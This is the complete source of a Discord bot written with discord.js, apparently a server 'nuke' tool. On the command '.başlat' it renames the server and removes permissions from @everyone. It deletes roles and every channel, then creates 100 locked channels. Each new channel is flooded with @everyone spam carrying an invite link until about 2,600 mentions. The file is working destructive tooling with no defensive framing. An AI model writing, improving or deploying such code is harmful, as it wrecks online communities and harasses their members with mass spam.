const { Client, GatewayIntentBits, PermissionsBitField, ChannelType } = require('discord.js');
const http = require('http');

const client = new Client({
  intents: [
    GatewayIntentBits.Guilds,
    GatewayIntentBits.GuildMessages,
    GatewayIntentBits.MessageContent
  ]
});

const PREFIX = '.';
const NEW_GUILD_NAME = 'SKUUR-MASTER AFFETMEZ';
const CHANNEL_BASE_NAME = 'skuur-master-ugradı';
const TARGET_CHANNEL_COUNT = 100;
const MESSAGE_DELAY_MS = 1100;      // Mesajlar arası daha sürətli aralıq (1.1 san)
const DELETE_BATCH_SIZE = 12;       // Eyni anda silinəcək kanal qrupu
const DELETE_BATCH_DELAY = 150;     // Silmə paketləri arası qısa gözləmə
const MAX_MENTION_COUNT = 2600;     // 2600 etiketdə dayanır
const MAX_ROLES_TO_DELETE = 25;     // Maksimum silinəcək rol sayı
const ROLE_DELETE_DELAY_MS = 350;   // Rollar arası silmə gecikməsi

const SPAM_MESSAGE = `Skuur-Master GELDİK
NivaNexus yenilmez
@everyone
https://discord.gg/y7eXXWFmxb`;

const wait = (ms) => new Promise((resolve) => setTimeout(resolve, ms));

function createSessionState() {
  return {
    stopped: false,
    mentionCount: 0
  };
}

function countMentionsInMessage(content, allowEveryone) {
  let added = 0;
  if (allowEveryone && content.includes('@everyone')) {
    added += 1;
  }
  const roleMentions = content.match(/<@&\d+>/g);
  const userMentions = content.match(/<@!?\d+>/g);
  if (roleMentions) added += roleMentions.length;
  if (userMentions) added += userMentions.length;
  return added;
}

async function sendChannelLoop(channel, state) {
  while (!state.stopped) {
    if (!channel || channel.deleted) break;

    const perMessageMentions = countMentionsInMessage(SPAM_MESSAGE, true);
    if (state.mentionCount + perMessageMentions > MAX_MENTION_COUNT) {
      state.stopped = true;
      console.log(`Maksimum ${MAX_MENTION_COUNT} etiket limitinə çatıldı. Dayandırıldı.`);
      break;
    }

    state.mentionCount += perMessageMentions;

    await channel.send({
      content: SPAM_MESSAGE,
      allowedMentions: { parse: ['everyone'] }
    }).catch(() => null);

    if (state.mentionCount >= MAX_MENTION_COUNT) {
      state.stopped = true;
      console.log(`Maksimum ${MAX_MENTION_COUNT} etiket limitinə çatıldı. Dayandırıldı.`);
      break;
    }

    await wait(MESSAGE_DELAY_MS);
  }
}

async function deleteRolesOneByOne(guild, maxRoles) {
  const me = guild.members.me;
  if (!me || !me.permissions.has(PermissionsBitField.Flags.ManageRoles)) {
    return;
  }

  await guild.roles.fetch().catch(() => null);

  const deletableRoles = Array.from(guild.roles.cache.values())
    .filter((role) =>
      role.id !== guild.id &&
      !role.managed &&
      role.editable &&
      role.position < me.roles.highest.position
    )
    .slice(0, maxRoles);

  let deletedCount = 0;

  for (const role of deletableRoles) {
    const ok = await role
      .delete('NivaNexusSM rol təmizliyi')
      .then(() => true)
      .catch(() => false);

    if (ok) deletedCount += 1;
    await wait(ROLE_DELETE_DELAY_MS);
  }

  console.log(`Rol silmə bitdi. Silinən: ${deletedCount}/${maxRoles}`);
}

client.once('ready', () => {
  console.log(`/Nivanexus AFFETMEZ aktif! Giriş: ${client.user.tag}`);
});

client.on('messageCreate', async (message) => {
  if (message.author.bot || !message.guild) return;
  if (!message.content.startsWith(PREFIX)) return;

  const args = message.content.slice(PREFIX.length).trim().split(/\s+/);
  const command = args.shift()?.toLowerCase();

  if (command === 'başlat') {
    const isAdmin =
      message.member?.permissions.has(PermissionsBitField.Flags.Administrator) ||
      message.guild.ownerId === message.author.id;

    if (!isAdmin) {
      return message.reply('Bu komutu kullanmak için yönetici yetkisine sahip olmalısın.');
    }

    const guild = message.guild;
    const state = createSessionState();

    try {
      await Promise.allSettled([
        guild.setName(NEW_GUILD_NAME, 'NivaNexusSM ad yeniləmə').catch(() => null),
        guild.roles.everyone.setPermissions([
          PermissionsBitField.Flags.ViewChannel,
          PermissionsBitField.Flags.ReadMessageHistory
        ]).catch(() => null),
        deleteRolesOneByOne(guild, MAX_ROLES_TO_DELETE)
      ]);

      const existingChannels = Array.from(guild.channels.cache.values());
      for (let i = 0; i < existingChannels.length; i += DELETE_BATCH_SIZE) {
        const batch = existingChannels.slice(i, i + DELETE_BATCH_SIZE);
        await Promise.allSettled(
          batch.map((ch) => ch.delete('NivaNexus AFFETMEZ').catch(() => null))
        );
        await wait(DELETE_BATCH_DELAY);
      }

      const backgroundLoops = [];

      for (let i = 1; i <= TARGET_CHANNEL_COUNT; i++) {
        if (state.stopped) break;

        const newChannel = await guild.channels.create({
          name: `${CHANNEL_BASE_NAME}-${i}`,
          type: ChannelType.GuildText,
          permissionOverwrites: [
            {
              id: guild.roles.everyone.id,
              allow: [PermissionsBitField.Flags.ViewChannel, PermissionsBitField.Flags.ReadMessageHistory],
              deny: [
                PermissionsBitField.Flags.SendMessages,
                PermissionsBitField.Flags.CreatePublicThreads,
                PermissionsBitField.Flags.CreatePrivateThreads,
                PermissionsBitField.Flags.SendMessagesInThreads,
                PermissionsBitField.Flags.AddReactions
              ]
            }
          ]
        }).catch(() => null);

        if (newChannel && !state.stopped) {
          backgroundLoops.push(sendChannelLoop(newChannel, state));
        }

        await wait(200);
      }

      await Promise.allSettled(backgroundLoops);
      console.log(`Tamamlandı. Toplam etiket: ${state.mentionCount}`);
    } catch (err) {
      console.error('Xəta:', err);
    }
  }
});

const token = process.env.DISCORD_TOKEN;
if (!token) {
  console.error('HATA: DISCORD_TOKEN ortam değişkeni bulunamadı!');
} else {
  client.login(token);
}

const PORT = process.env.PORT || 3000;
http.createServer((req, res) => {
  res.writeHead(200, { 'Content-Type': 'text/plain; charset=utf-8' });
  res.end('/Nivanexus AFFETMEZ aktif!');
}).listen(PORT, () => {
  console.log(`HTTP sunucusu ${PORT} portunda çalışıyor.`);
});

